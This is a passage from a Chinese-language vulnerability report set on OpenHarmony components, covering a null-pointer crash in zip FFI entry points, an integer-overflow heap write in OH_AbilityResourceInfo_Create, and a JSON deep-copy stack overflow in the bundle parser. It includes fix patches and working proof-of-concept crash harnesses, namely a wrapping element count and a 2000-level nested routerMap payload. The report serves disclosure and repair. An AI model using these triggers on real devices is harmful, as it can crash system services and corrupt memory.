['bash tools/harness/repro/bundle_cj_zip_null_errptr/run.sh          # 真库 trigger SIGSEGV exit 139; control exit 0', 'bash tools/harness/repro/bundle_cj_zip_null_errptr/run_gdb.sh      # gdb：libcj_bundle_manager_ffi 0x4e784 = zip_ffi.cpp:410']

### 4. 影响分析

**影响的代码模块**：foundation/bundlemanager/bundle_framework

**影响的功能模块**：foundation/bundlemanager/bundle_framework · interfaces/kits/cj/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 907747ddceef 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 3 = 运行实证 1 + 符号探测 2；not_affected 3；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在 zip_ffi.cpp / gzip_ffi.cpp / checksum_ffi.cpp 的全部 22 个带 `int32_t* errCode` 的导出入口首行增加 `if (errCode == nullptr) { APP_LOGE(...); return <0/空>; }`，并将 `*errCode = 0;` 保留在判空之后。补丁见 cases/bundle_cj_zip_null_errptr/patch.diff（镜像 patches/bundle_cj_zip_null_errptr.patch，覆盖 22 处）。

**修复补丁**（`patch.diff`）：
```diff
--- a/foundation/bundlemanager/bundle_framework/interfaces/kits/cj/src/zip_ffi.cpp
+++ b/foundation/bundlemanager/bundle_framework/interfaces/kits/cj/src/zip_ffi.cpp
@@ -407,6 +407,10 @@
 
 FFI_EXPORT void FfiBundleManagerZipCompress(void* ffiInst, ZipCompressParam* param, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        APP_LOGE("FfiBundleManagerZipCompress param check failed");
+        return;
+    }
     *errCode = 0;
     if (ffiInst == nullptr || param == nullptr) {
         *errCode = ERR_ZLIB_INTERNAL_STRUCT_ERROR;
@@ -420,6 +424,10 @@
 
 FFI_EXPORT void FfiBundleManagerZipCompress2(void* ffiInst, ZipCompressParam* param, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        APP_LOGE("FfiBundleManagerZipCompress2 param check failed");
+        return;
+    }
     *errCode = 0;
     if (ffiInst == nullptr || param == nullptr) {
         *errCode = ERR_ZLIB_INTERNAL_STRUCT_ERROR;
@@ -433,6 +441,10 @@
 
 FFI_EXPORT int32_t FfiBundleManagerZipCompressBound(void* ffiInst, int32_t sourceLen, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        APP_LOGE("FfiBundleManagerZipCompressBound param check failed");
+        return 0;
+    }
     *errCode = 0;
     if (ffiInst == nullptr) {
         *errCode = ERR_ZLIB_INTERNAL_STRUCT_ERROR;
@@ -445,6 +457,10 @@
 
 FFI_EXPORT int32_t FfiBundleManagerZipDeflate(void* ffiInst, CZStream* cStrm, int32_t flush, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        APP_LOGE("FfiBundleManagerZipDeflate param check failed");
+        return 0;
+    }
     *errCode = 0;
     if (ffiInst == nullptr || cStrm == nullptr) {
         *errCode = ERR_ZLIB_INTERNAL_STRUCT_ERROR;
@@ -457,6 +473,10 @@
 
 FFI_EXPORT int32_t FfiBundleManagerZipDeflateEnd(void* ffiInst, CZStream* cStrm, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        APP_LOGE("FfiBundleManagerZipDeflateEnd param check failed");
+        return 0;
+    }
     *errCode = 0;
     if (ffiInst == nullptr || cStrm == nullptr) {
         *errCode = ERR_ZLIB_INTERNAL_STRUCT_ERROR;
@@ -470,6 +490,10 @@
 FFI_EXPORT int32_t FfiBundleManagerZipDeflateInit2(
     void* ffiInst, CZStream* cStrm, DeflateInit2Param* param, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        APP_LOGE("FfiBundleManagerZipDeflateInit2 param check failed");
+        return 0;
+    }
     *errCode = 0;
     if (ffiInst == nullptr || cStrm == nullptr || param == nullptr) {
         *errCode = ERR_ZLIB_INTERNAL_STRUCT_ERROR;
@@ -482,6 +506,10 @@
 
 FFI_EXPORT void FfiBundleManagerZipGetZStream(void* ffiInst, CZStream* cStrm, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        APP_LOGE("FfiBundleManagerZipGetZStream param check failed");
+        return;
+    }
     *errCode = 0;
     if (ffiInst == nullptr || cStrm == nullptr) {
         *errCode = ERR_ZLIB_INTERNAL_STRUCT_ERROR;
@@ -494,6 +522,10 @@
 
 FFI_EXPORT int32_t FfiBundleManagerZipInflate(void* ffiInst, CZStream* cStrm, int32_t flush, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        APP_LOGE("FfiBundleManagerZipInflate param check failed");
+        return 0;
+    }
     *errCode = 0;
     if (ffiInst == nullptr || cStrm == nullptr) {
         *errCode = ERR_ZLIB_INTERNAL_STRUCT_ERROR;
@@ -506,6 +538,10 @@
 
 FFI_EXPORT int32_t FfiBundleManagerZipInflateEnd(void* ffiInst, CZStream* cStrm, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        APP_LOGE("FfiBundleManagerZipInflateEnd param check failed");
+        return 0;
+    }
     *errCode = 0;
     if (ffiInst == nullptr || cStrm == nullptr) {
         *errCode = ERR_ZLIB_INTERNAL_STRUCT_ERROR;
@@ -518,6 +554,10 @@
 
 FFI_EXPORT int32_t FfiBundleManagerZipInflateInit(void* ffiInst, CZStream* cStrm, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        APP_LOGE("FfiBundleManagerZipInflateInit param check failed");
+        return 0;
+    }
     *errCode = 0;
     if (ffiInst == nullptr || cStrm == nullptr) {
         *errCode = ERR_ZLIB_INTERNAL_STRUCT_ERROR;
@@ -530,6 +570,10 @@
 
 FFI_EXPORT int32_t FfiBundleManagerZipInflateInit2(void* ffiInst, CZStream* cStrm, int32_t windowBits, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        APP_LOGE("FfiBundleManagerZipInflateInit2 param check failed");
+        return 0;
+    }
     *errCode = 0;
     if (ffiInst == nullptr || cStrm == nullptr) {
         *errCode = ERR_ZLIB_INTERNAL_STRUCT_ERROR;
@@ -542,6 +586,10 @@
 
 FFI_EXPORT void FfiBundleManagerZipUnCompress(void* ffiInst, ZipCompressParam* param, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        APP_LOGE("FfiBundleManagerZipUnCompress param check failed");
+        return;
+    }
     *errCode = 0;
     if (ffiInst == nullptr || param == nullptr) {
         *errCode = ERR_ZLIB_INTERNAL_STRUCT_ERROR;
@@ -578,6 +626,10 @@
 
 FFI_EXPORT int64_t FfiBundleManagerGetOriginalSize(const char* compressedFile, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        APP_LOGE("FfiBundleManagerGetOriginalSize param check failed");
+        return 0;
+    }
     *errCode = 0;
     if (compressedFile == nullptr) {
         APP_LOGE("FfiBundleManagerGetOriginalSize param check failed");
--- a/foundation/bundlemanager/bundle_framework/interfaces/kits/cj/src/gzip_ffi.cpp
+++ b/foundation/bundlemanager/bundle_framework/interfaces/kits/cj/src/gzip_ffi.cpp
@@ -142,6 +142,10 @@
 
 FFI_EXPORT void FfiBundleManagerGZipDopen(void* ffiInst, int32_t fd, const char* mode, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        APP_LOGE("FfiBundleManagerGZipDopen param check failed");
+        return;
+    }
     *errCode = 0;
     if (ffiInst == nullptr || mode == nullptr) {
         *errCode = ERR_ZLIB_INTERNAL_STRUCT_ERROR;
@@ -155,6 +159,10 @@
 
 FFI_EXPORT void FfiBundleManagerGZipOpen(void* ffiInst, const char* path, const char* mode, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        APP_LOGE("FfiBundleManagerGZipOpen param check failed");
+        return;
+    }
     *errCode = 0;
     if (ffiInst == nullptr || path == nullptr || mode == nullptr) {
         *errCode = ERR_ZLIB_INTERNAL_STRUCT_ERROR;
@@ -168,6 +176,10 @@
 
 FFI_EXPORT int32_t FfiBundleManagerGZipEof(void* ffiInst, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        APP_LOGE("FfiBundleManagerGZipEof param check failed");
+        return 0;
+    }
     *errCode = 0;
     if (ffiInst == nullptr) {
         APP_LOGE("FfiBundleManagerGZipEof param check failed");
@@ -180,6 +192,10 @@
 
 FFI_EXPORT int32_t FfiBundleManagerGZipClose(void* ffiInst, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        APP_LOGE("FfiBundleManagerGZipClose param check failed");
+        return 0;
+    }
     *errCode = 0;
     if (ffiInst == nullptr) {
         *errCode = ERR_ZLIB_INTERNAL_STRUCT_ERROR;
@@ -192,6 +208,10 @@
 
 FFI_EXPORT int64_t FfiBundleManagerGZipWrite(void* ffiInst, uint8_t* buf, int64_t len, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        APP_LOGE("FfiBundleManagerGZipWrite param check failed");
+        return 0;
+    }
     *errCode = 0;
     if (ffiInst == nullptr || buf == nullptr || len <= 0) {
         *errCode = ERR_ZLIB_INTERNAL_STRUCT_ERROR;
@@ -204,6 +224,10 @@
 
 FFI_EXPORT int64_t FfiBundleManagerGZipRead(void* ffiInst, uint8_t* buf, int64_t len, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        APP_LOGE("FfiBundleManagerGZipRead param check failed");
+        return 0;
+    }
     *errCode = 0;
     if (ffiInst == nullptr || buf == nullptr || len <= 0) {
         *errCode = ERR_ZLIB_INTERNAL_STRUCT_ERROR;
@@ -216,6 +240,10 @@
 
 FFI_EXPORT int32_t FfiBundleManagerGZipPuts(void* ffiInst, const char* cstr, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        APP_LOGE("FfiBundleManagerGZipPuts param check failed");
+        return 0;
+    }
     *errCode = 0;
     if (ffiInst == nullptr || cstr == nullptr) {
         *errCode = ERR_ZLIB_INTERNAL_STRUCT_ERROR;
@@ -228,6 +256,10 @@
 
 FFI_EXPORT char* FfiBundleManagerGZipGets(void* ffiInst, uint8_t* buf, int64_t len, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        APP_LOGE("FfiBundleManagerGZipGets param check failed");
+        return nullptr;
+    }
     *errCode = 0;
     if (ffiInst == nullptr || buf == nullptr || len <= 0) {
         *errCode = ERR_ZLIB_INTERNAL_STRUCT_ERROR;
--- a/foundation/bundlemanager/bundle_framework/interfaces/kits/cj/src/checksum_ffi.cpp
+++ b/foundation/bundlemanager/bundle_framework/interfaces/kits/cj/src/checksum_ffi.cpp
@@ -46,6 +46,10 @@
 FFI_EXPORT uint64_t FfiBundleManagerChecksumCrc32(
     void* ffiInst, uint64_t crc, uint8_t* buf, uint64_t len, int32_t* errCode)
 {
+    if (errCode == nullptr) {
+        APP_LOGE("FfiBundleManagerChecksumCrc32 param check failed");
+        return 0;
+    }
     *errCode = 0;
     if (ffiInst == nullptr || buf == nullptr) {
         *errCode = ERR_ZLIB_INTERNAL_STRUCT_ERROR;

```

---

## bundle_ndk_resourceinfo_int_overflow

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/bundlemanager/bundle_framework |
| 源码文件 | interfaces/kits/native/bundle/src/ability_resource_info.cpp:109-122 |
| 关键行号 | — |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-190, CWE-787 |

> 源码片段（`interfaces/kits/native/bundle/src/ability_resource_info.cpp:109-122` 关键行号 —，摘自案例目录 `source_snippet.txt`）：

```c
    }
    return true;
}

void ResetResourceInfo(OH_NativeBundle_AbilityResourceInfo* resourceInfo, size_t count)
{
    if (resourceInfo == nullptr || count == 0) {
        return;
    }
    for (size_t i = 0; i < count; ++i) {
        resourceInfo[i].appIndex = 0;
        resourceInfo[i].isDefaultApp = false;
        resourceInfo[i].bundleName = nullptr;
        resourceInfo[i].moduleName = nullptr;
        resourceInfo[i].abilityName = nullptr;
        resourceInfo[i].label = nullptr;
        resourceInfo[i].drawableIcon = nullptr;
    }
}

bool ReleaseResourceInfo(OH_NativeBundle_AbilityResourceInfo* resourceInfo, size_t count)
{

```

### 2. 漏洞详细描述

OH_AbilityResourceInfo_Create 用 malloc(elementSize * sizeof(OH_NativeBundle_AbilityResourceInfo)) 分配，随后 ResetResourceInfo(p, elementSize) 按 elementSize 个元素写入。elementSize 是公开 NDK 参数，只对 0 做了校验，无上界检查——乘积在 size_t 上回绕后分配出小于一个元素的缓冲，写入立即越界。

**触发条件**：调用 OH_AbilityResourceInfo_Create(n)，令 n × sizeof(OH_NativeBundle_AbilityResourceInfo) 在 size_t 上回绕到小于一个元素的值（本环境 sizeof = 48，取 n = 2^64/48 + 1 时乘积为 32）。malloc 成功返回 32 字节，ResetResourceInfo 随即按 48 字节/元素写入。

**影响路径**：应用进程调用公开 NDK 接口 OH_AbilityResourceInfo_Create(elementSize)（ability_resource_info.cpp:144-157）传入超大 elementSize；L151 malloc(elementSize * sizeof(...)) 发生 size_t 乘法回绕后分配过小缓冲，L157 ResetResourceInfo 按 elementSize 写入导致越界写。仅需普通 NDK 调用能力。

### 3. PoC 源代码

```c
/* Malformed-input client for OH_AbilityResourceInfo_Create (CWE-190 -> CWE-787).
 *
 * Defect, in OH's own source:
 *   interfaces/kits/native/bundle/src/ability_resource_info.cpp:151-157
 *     OH_NativeBundle_AbilityResourceInfo* p =
 *         malloc(elementSize * sizeof(OH_NativeBundle_AbilityResourceInfo));
 *     ResetResourceInfo(p, elementSize);      // writes elementSize elements
 *
 * elementSize is a public NDK parameter guarded only against 0. Pick a value
 * where the product wraps modulo 2^64 to something smaller than one element and
 * the allocation succeeds while ResetResourceInfo immediately writes past it.
 *
 * Usage: ./poc_resinfo <create|destroy>
 *   create  : calls OH_AbilityResourceInfo_Create with a wrapping elementSize
 *   destroy : control — calls it with a normal size (1)
 *
 * The element size is obtained from OH_NativeBundle_GetSize(), so no struct
 * layout is hardcoded here.
 */
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "ability_resource_info.h"

int main(int argc, char **argv)
{
    if (argc != 2 || (strcmp(argv[1], "create") && strcmp(argv[1], "destroy"))) {
        fprintf(stderr, "usage: %s create|destroy\n", argv[0]);
        return 2;
    }

    size_t elem = (size_t)OH_NativeBundle_GetSize();
    if (elem == 0) {
        fprintf(stderr, "GetSize returned 0\n");
        return 3;
    }

    size_t count;
    if (!strcmp(argv[1], "create")) {
        /* floor(2^64 / elem) + 1：乘积回绕到不足一个元素 */
        count = (SIZE_MAX / elem) + 1;
    } else {
        count = 1;   /* 对照：正常规模 */
    }

    printf("case=resinfo_%s elemSize=%zu count=%zu (count*elem mod 2^64 = %zu)\n",
           argv[1], elem, count, (size_t)(count * elem));
    fflush(stdout);

    OH_NativeBundle_AbilityResourceInfo *p = OH_AbilityResourceInfo_Create(count);
    printf("case=resinfo_%s returned %p\n", argv[1], (void *)p);
    return 0;
}

```

**PoC 使用方法**：
依赖与运行参数以本案 PoC 文件注释、README 及验证驱动为准。

未提供经过独立复跑的完整命令时，报告保留为待补充状态。

### 4. 影响分析

**影响的代码模块**：foundation/bundlemanager/bundle_framework

**影响的功能模块**：foundation/bundlemanager/bundle_framework · interfaces/kits/native/bundle/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v6.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 89882654172b 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 2 = 运行实证 1 + 符号探测 1；not_affected 4；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在 L146 的零值校验之后加上界检查：if (elementSize > SIZE_MAX / sizeof(OH_NativeBundle_AbilityResourceInfo)) { 返回 nullptr 并记录错误 }。或改用 calloc(elementSize, sizeof(T)) 并在返回 nullptr 时统一处理——但 calloc 同样会回绕，仍需显式上界判断。

**修复补丁**（`patch.diff`）：
```diff
# 修复建议补丁（bundle_ndk_resourceinfo_int_overflow）
# 口径：OH_AbilityResourceInfo_Create 在 elementSize == 0 校验之后补上界判断，
#       取 size_t 溢出临界值；与同目录 native_interface_bundle.cpp 的 MAX_ALLOWED_SIZE 写法同源。
# 基线：/d/oh_full 对应检出（见 case.json）
# 生成：2026-12-15，由原始源文件机械生成
--- a/foundation/bundlemanager/bundle_framework/interfaces/kits/native/bundle/src/ability_resource_info.cpp
+++ b/foundation/bundlemanager/bundle_framework/interfaces/kits/native/bundle/src/ability_resource_info.cpp
@@ -147,6 +147,11 @@
         APP_LOGE("failed due to the length of value is 0");
         return nullptr;
     }
+    // 上界校验：elementSize * sizeof(...) 会回绕到小于一个元素，导致分配不足而越界写
+    if (elementSize > SIZE_MAX / sizeof(OH_NativeBundle_AbilityResourceInfo)) {
+        APP_LOGE("failed due to the length of value is too large");
+        return nullptr;
+    }
 
     OH_NativeBundle_AbilityResourceInfo* abilityResourceInfo = static_cast<OH_NativeBundle_AbilityResourceInfo *>(
         malloc(elementSize * sizeof(OH_NativeBundle_AbilityResourceInfo)));

```

---

## bundle_router_map_deep_copy_stack_overflow

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/bundlemanager/bundle_framework |
| 源码文件 | foundation/bundlemanager/bundle_framework/services/bundlemgr/src/bundle_parser.cpp:634-652（CheckRouterData 按值传 nlohmann::json） |
| 关键行号 | [634, 697] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-674 |

> 源码片段（`foundation/bundlemanager/bundle_framework/services/bundlemgr/src/bundle_parser.cpp:634-652（CheckRouterData 按值传 nlohmann::json）` 关键行号 [634, 697]，摘自案例目录 `source_snippet.txt`）：

```c
    for (const std::string &ipcGroupId : declaredIds) {
        if (seenIds.size() >= ServiceConstants::MAX_IPC_GROUP_IDS_COUNT) {
            APP_LOGD("ipcGroupIds exceed max count, stop parsing");
            break;
        }
        if (BundleUtil::TryAddIpcGroupId(seenIds, ipcGroupId)) {
            ipcGroupIds.emplace_back(ipcGroupId);
        }
    }
    APP_LOGD("parse ipcGroupIds success, count:%{public}zu", ipcGroupIds.size());
    return ipcGroupIds;
}

ErrCode BundleParser::ParseExtTypeConfig(
    const std::string &configFile, std::set<std::string> &extensionTypeList) const
{
    nlohmann::json jsonBuf;
    if (!ReadFileIntoJson(configFile, jsonBuf)) {
        return ERR_APPEXECFWK_PARSE_FILE_FAILED;
    }

    PreBundleProfile preBundleProfile;
    return preBundleProfile.TransformJsonToExtensionTypeList(jsonBuf, extensionTypeList);
}

bool BundleParser::CheckRouterData(const nlohmann::json &data) const
{

```

### 2. 漏洞详细描述

BundleParser::ParseRouterArray（L654-697）解析 routerMap profile：L671 `nlohmann::json routerJson = jsonBuf.at(ROUTER_MAP);` 按值拷贝整个 routerMap 子树（不关于 ROUTER_MAP 的引用）。nlohmann::json 的拷贝构造与析构按每层嵌套递归，恶意 profile 构造深层嵌套（如 2000 层数组）即可在 128KB 线程栈上栈溢出，SIGSEGV 发生在 bundlemgr 服务进程，导致安装/查询路由表相关的 BMS 崩溃重启。同一函数 L687-689 对 customData 先 `object[...].dump().size()` 再做 <=4096 检查：每个控制字符 dump 膨胀为 6 字节（约 20 倍内存放大），且 dump() 递归；上游 MR !12628 同时修复两处（值拷贝改 const 引用；新增迭代式的 IsJsonNestedWithinDepth/IsJsonDumpWithinLength 前置校验并在 dump 后二次精确比对）。

**触发条件**：将含深层嵌套 routerMap 的 JSON profile 放入 HAP（routerMap 字段值写成 2000 层嵌套数组），使 BMS 在解析路由表时调用 BundleParser::ParseRouterArray；在 128KB 线程栈（上游测得该值；harness 显式 pthread_attr_setstacksize(128KB)）下 nlohmann 值拷贝逐层递归 → 栈溢出。需要安装/共享包链路把该 profile 写入路由存储或触发 GetRouterInfoForSharedBundle；未做设备端到端安装验证。

**影响路径**：HAP 内 routerMap profile 文本（module.json 的 routerMap / router_map.json）→ BundleDataMgr::InsertRouterInfo / GetJsonProfileByExtractor 写入；读取查询时 RouterDataStorageRdb::GetRouterInfo（router_data_storage_rdb.cpp:137,188）或 BundleDataMgr::GetRouterInfoForSharedBundle（bundle_data_mgr.cpp:5030）调用 BundleParser::ParseRouterArray；bundle_parser.cpp:671 值拷贝 routerMap 子树

### 3. PoC 源代码

```c
/* Equivalent ASan harness for the routerMap JSON deep-copy stack overflow
 * (CWE-674 unbounded recursion -> stack exhaustion in BundleParser::ParseRouterArray).
 *
 * Case: bundle_router_map_deep_copy_stack_overflow
 * Defect: foundation/bundlemanager/bundle_framework/services/bundlemgr/src/bundle_parser.cpp
 *   (本地 2026-12-10 快照，修复前)
 *   - L671: `nlohmann::json routerJson = jsonBuf.at(ROUTER_MAP);` deep-copies the whole
 *     routerMap subtree by value. nlohmann::json copy/destruction recurse per nesting
 *     level, so a hostile routerMap profile with thousands of nested arrays overflows
 *     the 128KB worker stack before the is_array()/object checks run.
 *   - L687-689: customData is dump()'ed before its size is checked (separate upstream fix;
 *     not exercised here).
 *
 * Upstream fix 87847710 / MR !12628 (2026-12-14): bind `const nlohmann::json &routerJson`
 * instead of copying, and validate customData depth/size iteratively before dump().
 *
 *   ./repro control   shallow routerMap -> ERR_OK, 1 item, customData kept
 *   ./repro trigger   routerMap nested 2000 arrays on a 128KB thread stack -> stack overflow
 */
#include "shim.h"

#include <pthread.h>

#include <cstdio>
#include <cstring>
#include <string>
#include <vector>

namespace OHOS {
namespace AppExecFwk {
#include "extracted.inc"
}  // namespace AppExecFwk
}  // namespace OHOS

using namespace OHOS::AppExecFwk;

static constexpr int TRIGGER_DEPTH = 2000;

struct WorkerArg {
    std::string payload;
    bool control = false;
    bool probe = false;
    ErrCode ret = -1;
    size_t count = 0;
    std::string custom;
};

static std::string makeDeepRouterMap(int depth)
{
    std::string json = "{\"routerMap\":";
    json.append(static_cast<size_t>(depth), '[');
    json += "1";
    json.append(static_cast<size_t>(depth), ']');
    json += "}";
    return json;
}

static void *worker(void *p)
{
    WorkerArg *arg = static_cast<WorkerArg *>(p);
    if (arg->probe) {
        /* Show the real nlohmann parser itself survives this depth on the same
         * 128KB stack; the crash comes from the by-value copy at L671. */
        fprintf(stderr, "[probe] nlohmann::json::parse on 128KB stack ... ");
        fflush(stderr);
        nlohmann::json probeJson = nlohmann::json::parse(arg->payload, nullptr, false, true);
        fprintf(stderr, "ok discarded=%d\n", probeJson.is_discarded() ? 1 : 0);
        fflush(stderr);
    }
    BundleParser parser;
    std::vector<RouterItem> routerArray;
    fprintf(stderr, "[run] %s BundleParser::ParseRouterArray(payload=%zu bytes)\n",
        arg->control ? "control" : "trigger", arg->payload.size());
    fflush(stderr);
    arg->ret = parser.ParseRouterArray(arg->payload, routerArray);
    arg->count = routerArray.size();
    if (!routerArray.empty()) {
        arg->custom = routerArray.front().customData;
    }
    fprintf(stderr, "[run] ParseRouterArray returned %d routerArray.size=%zu customData=%s\n",
        arg->ret, arg->count, arg->custom.empty() ? "<empty>" : arg->custom.c_str());
    fflush(stderr);
    return nullptr;
}

int main(int argc, char **argv)
{
    const bool control = (argc > 1 && strcmp(argv[1], "control") == 0);
    WorkerArg arg;
    arg.control = control;
    if (control) {
        arg.payload = "{\"routerMap\":[{\"name\":\"route\",\"customData\":{\"k\":\"v\"}}]}";
    } else {
        arg.payload = makeDeepRouterMap(TRIGGER_DEPTH);
        arg.probe = true;
    }

    pthread_attr_t attr;
    pthread_attr_init(&attr);
    pthread_attr_setstacksize(&attr, 128 * 1024);
    pthread_t tid;
    int rc = pthread_create(&tid, &attr, worker, &arg);
    if (rc != 0) {
        fprintf(stderr, "[run] pthread_create failed rc=%d\n", rc);
        return 2;
    }
    pthread_join(tid, nullptr);

    if (control) {
        bool ok = (arg.ret == ERR_OK && arg.count == 1 && arg.custom == "{\"k\":\"v\"}");
        fprintf(stderr, "[run] control %s\n", ok ? "PASS" : "FAIL");
        return ok ? 0 : 1;
    }
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/router_map_depth/build.sh          # trigger -> ASan stack-overflow (stack exhausted), exit 1', 'bash tools/harness/repro/router_map_depth/build.sh control  # ERR_OK, 1 item, customData kept, exit 0']

### 4. 影响分析

**影响的代码模块**：foundation/bundlemanager/bundle_framework

**影响的功能模块**：foundation/bundlemanager/bundle_framework · services/bundlemgr/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: ✅ fixed（分支实证：该分支基线已含修复）

（本案例 6 分支：affected 4 = 符号探测 4；not_affected 1；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

与上游 MR !12628 一致：把 ParseRouterArray L671 的值拷贝改为 `const nlohmann::json &routerJson = jsonBuf.at(ROUTER_MAP);`，CheckRouterData 参数改为 const 引用；并在处理 customData 前先用迭代式深度+序列化长度下界检查（BundleUtil::IsJsonNestedWithinDepth / IsJsonDumpWithinLength，深度上限 1000、长度 4096）拒绝超深/超长子树，dump 后再精确比较长度。补丁见 cases/bundle_router_map_deep_copy_stack_overflow/patch.diff（镜像 patches/bundle_router_map_deep_copy_stack_overflow.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/foundation/bundlemanager/bundle_framework/services/bundlemgr/src/bundle_parser.cpp
+++ b/foundation/bundlemanager/bundle_framework/services/bundlemgr/src/bundle_parser.cpp
@@ -631,7 +631,7 @@
     return preBundleProfile.TransformJsonToExtensionTypeList(jsonBuf, extensionTypeList);
 }
 
-bool BundleParser::CheckRouterData(nlohmann::json data) const
+bool BundleParser::CheckRouterData(const nlohmann::json &data) const
 {
     if (data.find(ROUTER_MAP_DATA) == data.end()) {
         APP_LOGW("data is not existed");
@@ -641,7 +641,8 @@
         APP_LOGW("data is not a json object");
         return false;
     }
-    for (nlohmann::json::iterator kt = data.at(ROUTER_MAP_DATA).begin(); kt != data.at(ROUTER_MAP_DATA).end(); ++kt) {
+    for (nlohmann::json::const_iterator kt = data.at(ROUTER_MAP_DATA).begin();
+        kt != data.at(ROUTER_MAP_DATA).end(); ++kt) {
         // check every value is string
         if (!kt.value().is_string()) {
             APP_LOGW("Error: Value in data object for key %{public}s must be a string", kt.key().c_str());
@@ -668,7 +669,9 @@
         APP_LOGE("routerMap no exist");
         return ERR_APPEXECFWK_PARSE_PROFILE_PROP_TYPE_ERROR;
     }
-    nlohmann::json routerJson = jsonBuf.at(ROUTER_MAP);
+    // reference instead of copy: json copy construction recurses per nesting level,
+    // a deep copy of a hostile routerMap overflows the 128KB thread stack
+    const nlohmann::json &routerJson = jsonBuf.at(ROUTER_MAP);
     if (!routerJson.is_array()) {
         APP_LOGE("json under routerMap is not a json array");
         return ERR_APPEXECFWK_PARSE_PROFILE_PROP_TYPE_ERROR;

```

---

## calendar-cj-eventfree-invalid-free

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | applications/standard/calendardata |
| 源码文件 | calendarmanager/cj/src/cj_calendar.cpp:262-302（CArrEventfree，free(&arr.head[i]) 在 L300） |
| 关键行号 | [262, 302] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-416, CWE-590 |

> 源码片段（`calendarmanager/cj/src/cj_calendar.cpp:262-302（CArrEventfree，free(&arr.head[i]) 在 L300）` 关键行号 [262, 302]，摘自案例目录 `source_snippet.txt`）：

```c
            }
        }
    }

    void CJCalendar::CArrEventfree(CArrEvents arr)
    {
        if (arr.head == nullptr) {
            return;
        }
        for (int64_t i = 0; i < arr.size; i++) {
            if (arr.head[i].title != nullptr) {
                free(arr.head[i].title);
            }
            if (arr.head[i].timeZone != nullptr) {
                free(arr.head[i].timeZone);
            }
            if (arr.head[i].description != nullptr) {
                free(arr.head[i].description);
            }
            if (arr.head[i].service.description != nullptr) {
                free(arr.head[i].service.description);
            }
            if (arr.head[i].service.type != nullptr) {
                free(arr.head[i].service.type);
            }
            if (arr.head[i].service.uri != nullptr) {
                free(arr.head[i].service.uri);
            }
            if (arr.head[i].identifier != nullptr) {
